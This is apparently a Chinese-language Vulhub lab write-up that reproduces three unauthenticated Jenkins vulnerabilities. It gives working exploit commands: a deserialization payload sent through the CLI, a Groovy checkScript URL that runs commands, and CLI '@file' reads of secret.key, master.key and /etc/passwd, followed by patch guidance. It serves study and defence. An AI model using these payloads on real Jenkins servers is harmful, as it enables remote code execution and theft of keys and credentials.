---
title: Jenkins
published: 2026-11-24T14:00:00+08:00
description: 全面解析 Jenkins 常见的未授权远程代码执行与文件读取漏洞。涵盖 CVE-2017-1000353（CLI SignedObject 反序列化绕过黑名单 RCE）、CVE-2018-1000861（Stapler 动态路由 + Groovy 沙盒绕过 RCE）、CVE-2024-23897（CLI args4j 任意文件读取）。
image: images/Pasted image 20261124152609.png
tags:
  - Vulhub
  - CVE
category: Vulhub靶场
draft: true
pinned: false
lang: zh-CN
author: Ynm
comment: true
---

| 项目          | 详情                                                            |
| ----------- | ------------------------------------------------------------- |
| **攻击机**     | Kali Linux（IP：192.168.197.128）                                |
| **靶机**      | Ubuntu Server 24.04（IP：192.168.197.88）                        |
| **CVSS 评分** | CVE-2017-1000353: 9.8（严重） / CVE-2018-1000861: 9.8（严重） / CVE-2024-23897: 9.8（严重） |
| **典型漏洞编号**  | CVE-2017-1000353 / CVE-2018-1000861 / CVE-2024-23897         |
| **影响组件**    | Jenkins weekly ≤ 2.56/2.153/2.441、LTS ≤ 2.46.1/2.138.3/2.426.2 |
| **漏洞类型**    | 反序列化 RCE / 动态路由 ACL 绕过 + 沙盒绕过 RCE / 任意文件读取                   |
| **利用条件**    | 均无需认证，仅需可访问 Jenkins Web/CLI 端口（8080 / 50000）                 |
| **核心原理**    | SignedObject 二次反序列化绕过黑名单、Stapler 路由越权调用 + Groovy 沙盒外执行、args4j `@文件` 展开 |

## 一、漏洞原理

Jenkins 是一款广泛使用的开源自动化服务器（CI/CD）。它对外暴露了 Web 界面、CLI 命令行接口以及基于 Stapler 的动态路由框架，这些组件在历史上多次出现严重的未授权漏洞。本次复现涵盖以下三类：

1. **CVE-2017-1000353（CLI 反序列化未授权 RCE）**：Jenkins CLI 基于 remoting 协议通过 Java 原生序列化交换对象。Jenkins 此前用「黑名单」过滤危险类来防御反序列化攻击，但攻击者可构造一个 `java.security.SignedObject`，将内层恶意序列化对象包入其中。服务端对顶层 `SignedObject` 反序列化时黑名单不命中，而 `SignedObject` 内部会用**一个新的 `ObjectInputStream`** 再次反序列化其字节数组，从而触发 gadget 链、执行任意命令，绕过黑名单防护。
2. **CVE-2018-1000861（Stapler 动态路由 + Groovy 沙盒绕过未授权 RCE）**：这是两层缺陷叠加的攻击链。其一，Stapler 框架把 URL 路径逐段映射到 Java 对象的方法，`MetaClass.java` 解析 URL 调用方法时缺乏访问控制，攻击者可经 `securityRealm/user/admin/.../descriptorByName/...` 等路径在未登录状态下越权调用内部对象；其二，`SecureGroovyScript` 的 `checkScript` 在沙盒执行脚本前先做语法校验，而该校验**运行在沙盒之外**，攻击者把命令执行逻辑写进类构造函数，借助 Groovy 元编程使脚本在「校验」瞬间即完成命令执行，形成未授权 RCE。
3. **CVE-2024-23897（CLI 接口任意文件读取）**：Jenkins CLI 使用 [args4j](https://github.com/kohsuke/args4j) 解析命令行参数，该库默认启用 `expandAtFiles` 特性——把以 `@` 开头、后跟文件路径的参数**替换为该文件内容**。受影响版本未禁用此功能，攻击者即可读取 Jenkins 控制器上的任意文件：有 `Overall/Read` 权限（或开启「匿名用户可读」）可读全文，匿名无权限时只能通过报错读取文件第一行。

---
## 二、漏洞复现

靶场来自 Vulhub，环境目录如下：

```bash wrap
root@Ubuntu:~/vulhub/jenkins# ls
CVE-2017-1000353  CVE-2018-1000861  CVE-2024-23897
```

### 1. CVE-2017-1000353（CLI 反序列化未授权 RCE）

该漏洞的成因是 Jenkins CLI 反序列化黑名单可被 `SignedObject` 二次反序列化绕过。

**环境搭建：**

```bash wrap
cd /vulhub/jenkins/CVE-2017-1000353
docker compose up -d
```

启动 Jenkins 2.46.1。等待服务器完全启动后访问 `http://your-ip:8080`，即可看到 Jenkins 已成功运行，无需手动安装。

**漏洞复现：** 利用分两步，先生成恶意序列化载荷，再发送到目标 Jenkins。

第一步，下载 [CVE-2017-1000353-1.1-SNAPSHOT-all.jar](https://github.com/vulhub/CVE-2017-1000353/releases/download/1.1/CVE-2017-1000353-1.1-SNAPSHOT-all.jar) 生成包含待执行命令的序列化对象：

```bash wrap
java -jar CVE-2017-1000353-1.1-SNAPSHOT-all.jar jenkins_poc.ser "touch /tmp/success"
# jenkins_poc.ser 是生成的输出文件名
# "touch ..." 是要执行的命令
```

> **注意**：生成 payload 的 Java 版本很关键，建议使用 OpenJDK 8u292，其他版本可能导致 payload 无法成功利用。也可用 Docker 生成：
>
> ```bash
> docker run --rm -v $(pwd):/tmp openjdk:8u292 bash -c "cd /tmp && java -jar CVE-2017-1000353-1.1-SNAPSHOT-all.jar jenkins_poc.ser \"touch /tmp/success\""
> ```

第二步，下载 [exploit.py](https://github.com/vulhub/CVE-2017-1000353/blob/master/exploit.py)，用 Python 3 发送 payload：

```bash wrap
python exploit.py http://your-ip:8080 jenkins_poc.ser
```

**验证**：进入容器检查是否创建了 `/tmp/success`，文件存在即表明远程代码执行成功。

### 2. CVE-2018-1000861（Stapler 动态路由 + Groovy 沙盒绕过 RCE）

该漏洞的成因是 Stapler 动态路由缺乏访问控制，叠加 Groovy 沙盒语法检查在沙盒外执行。

**环境搭建：**

```bash wrap
cd /vulhub/jenkins/CVE-2018-1000861
docker compose up -d
```

启动 Jenkins 2.138，相关漏洞插件（Script Security 等）已预先安装。等待完全启动后访问 `http://your-ip:8080`，无需任何手动安装。

**漏洞复现：** 使用 @orangetw 提供的[一键化 POC 脚本](https://github.com/orangetw/awesome-jenkins-rce-2019)，发送如下请求即可执行命令：

```text wrap
http://your-ip:8080/securityRealm/user/admin/descriptorByName/org.jenkinsci.plugins.scriptsecurity.sandbox.groovy.SecureGroovyScript/checkScript
?sandbox=true
&value=public class x {
  public x(){
    "touch /tmp/success".execute()
  }
}
```

**验证**：`/tmp/success` 文件被成功创建即证实远程代码执行漏洞存在。

> 小技巧：将命令十六进制编码后嵌入构造函数、再用 `decodeHex()` 还原调用 `.execute()`，可规避空格、引号等特殊字符的传输问题。

### 3. CVE-2024-23897（CLI 接口任意文件读取）

该漏洞的成因是 args4j 的 `expandAtFiles` 特性默认开启且未被禁用，导致 `@文件` 参数被展开为文件内容。

**环境搭建：**

```bash wrap
cd /vulhub/jenkins/CVE-2024-23897
docker compose up -d
```

启动 Jenkins 2.441。服务启动后访问 `http://your-ip:8080/`，默认管理员账号密码为 `admin` / `vulhub`。

**漏洞复现：** 使用官方命令行客户端（在 `http://localhost:8080/jnlpJars/jenkins-cli.jar` 下载）。

第一步，读取 `/proc/self/environ` 定位 Jenkins 基础目录，可找到 `JENKINS_HOME=/var/jenkins_home`：

```bash wrap
java -jar jenkins-cli.jar -s http://localhost:8080/ -http help 1 "@/proc/self/environ"
```

第二步，读取该目录下的敏感文件（匿名情况下只能通过报错读取第一行）：

```bash wrap
java -jar jenkins-cli.jar -s http://localhost:8080/ -http help 1 "@/var/jenkins_home/secret.key"
java -jar jenkins-cli.jar -s http://localhost:8080/ -http help 1 "@/var/jenkins_home/secrets/master.key"
```

第三步，完整读取（靶场开启了「匿名用户可读」，可直接用 `connect-node` 读取整个文件）：

```bash wrap
java -jar jenkins-cli.jar -s http://localhost:8080/ -http connect-node "@/etc/passwd"
```

**验证**：能回显 `/etc/passwd` 全文或 `secret.key` 首行内容，即证实任意文件读取漏洞存在。

---
## 三、漏洞原理总结

| 漏洞类型                | 核心成因                                   | 利用特征                              |
| :------------------ | :------------------------------------- | :------------------------------- |
| **CVE-2017-1000353** | `SignedObject` 二次反序列化绕过黑名单             | 构造序列化对象经 CLI 发送，`touch /tmp/success` |
| **CVE-2018-1000861** | Stapler 路由越权调用 + Groovy 沙盒外语法校验执行      | `checkScript` 接口构造函数内 `.execute()` |
| **CVE-2024-23897**   | args4j `expandAtFiles` 将 `@文件` 展开为文件内容 | `jenkins-cli.jar help/connect-node @/path` |

**核心本质**：Jenkins 的这几个严重漏洞都集中在**对外暴露的 CLI/动态路由接口**上，且**均无需认证**。前两者是反序列化/沙盒绕过导致的未授权 RCE，第三者则是「功能特性默认开启且未禁用」导致的任意文件读取，读取能力取决于匿名读权限。在实战中，看到 Jenkins 就应优先确认版本、匿名读权限与 CLI 是否可达，并留意 `secret.key` / `master.key` 泄露后可向 RCE 演进。

---
## 四、修复方案

1. **及时升级版本**：
   - 修复 CVE-2017-1000353 需升级至 Jenkins weekly 2.57 / LTS 2.46.2 及以上（将 `SignedObject` 加入黑名单，并默认弃用 remoting 版 CLI）；
   - 修复 CVE-2018-1000861 需升级至 weekly 2.154 / LTS 2.138.4（或 2.150.1）及以上，并将 Script Security 插件升级到 1.49+；
   - 修复 CVE-2024-23897 需升级至 weekly 2.442 / LTS 2.426.3（或 2.440.1）及以上。
2. **收紧接口与权限**：
   - 无法立即升级时，临时禁用 CLI 访问（CLI 是 CVE-2017-1000353 与 CVE-2024-23897 的共同入口）；
   - 关闭「Allow anonymous read access」，遵循最小权限原则，仅授予必要的 `Overall/Read`；
   - 不要将 Jenkins 控制器直接暴露到公网，使用反向代理 + 认证、防火墙/安全组限制来源 IP。
3. **事后处置**：CVE-2024-23897 利用后应轮换所有可读的密钥、SSH key 与凭据（`secret.key`、`master.key` 等一旦泄露可用于伪造、解密凭据）。
4. **精简插件**：仅安装必要插件并及时更新，减少如 Script Security / Pipeline 沙盒绕过等攻击面。

> 安全提示：本文所有内容仅用于授权范围内的安全研究与漏洞验证，请勿对未授权的系统实施攻击行为。
